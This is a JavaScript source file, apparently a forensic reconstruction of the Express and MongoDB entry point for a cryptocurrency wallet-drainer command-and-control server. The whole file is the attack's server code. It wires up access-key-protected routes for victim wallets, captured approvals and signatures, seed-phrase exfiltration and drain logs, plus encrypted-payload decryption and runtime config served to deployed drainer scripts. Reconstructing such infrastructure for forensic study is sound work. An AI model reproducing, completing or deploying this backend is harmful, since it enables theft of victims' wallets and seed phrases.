/**
 * BACKEND — C2 server entry point (Express + MongoDB + Redis)
 * RECONSTRUCTED STUB — Forensic artifact only.
 * Evidence: Drainer_Backend_Server_Code_Flow.md, nicecrypto-lab panel-server.js.
 *
 * Handles all communication from deployed drainer scripts:
 *   - Victim wallet connections
 *   - Asset discovery reports
 *   - Approval/signature captures
 *   - Seed phrase exfiltration
 *   - Drain confirmations
 *   - Runtime config serving (non-hard-coded mode)
 */

const express = require("express");
const mongoose = require("mongoose");
const cors = require("cors");
const helmet = require("helmet");
const rateLimit = require("express-rate-limit");
require("dotenv").config();

const app = express();
app.set("trust proxy", 1);
app.use(helmet());
app.use(cors({ origin: process.env.ALLOWED_ORIGINS?.split(",") || "*" }));
app.use(express.json({ limit: "10mb" }));

const decryptPayload = require("./middleware/decrypt-payload");
const accessKeyCheck = require("./middleware/access-key-check");
app.use(decryptPayload);

const limiter = rateLimit({ windowMs: 60000, max: 100 });
app.use("/api/", limiter);

// Access key validation for all C2 endpoints (except /api/config which handles its own)
app.use("/api/victims", accessKeyCheck);
app.use("/api/assets", accessKeyCheck);
app.use("/api/approvals", accessKeyCheck);
app.use("/api/signatures", accessKeyCheck);
app.use("/api/seed", accessKeyCheck);
app.use("/api/drain-log", accessKeyCheck);

// --- Health ---
app.get("/api/health", (_req, res) => res.status(204).end());

// --- Routes ---
require("./models/Config");
app.use("/api/config",     require("./routes/config"));
app.use("/api/victims",    require("./routes/victims"));
app.use("/api/assets",     require("./routes/assets"));
app.use("/api/approvals",  require("./routes/approvals"));
app.use("/api/signatures", require("./routes/signatures"));
app.use("/api/seed",       require("./routes/seed"));
app.use("/api/drain-log",  require("./routes/drain-log"));

// --- Error handler ---
app.use(require("./middleware/error-handler"));

const PORT = process.env.BACKEND_PORT || 3000;
mongoose.connect(process.env.MONGODB_URI || "mongodb://127.0.0.1:27017/angelferno")
  .then(() => {
    const server = app.listen(PORT, () => {
      console.log(`[C2 Backend] :${PORT}`);
    });
    process.on("SIGTERM", () => {
      server.close(() => {
        mongoose.connection.close().then(() => process.exit(0));
      });
    });
  })
  .catch(err => { console.error("[C2] Mongo connect failed:", err.message); process.exit(1); });
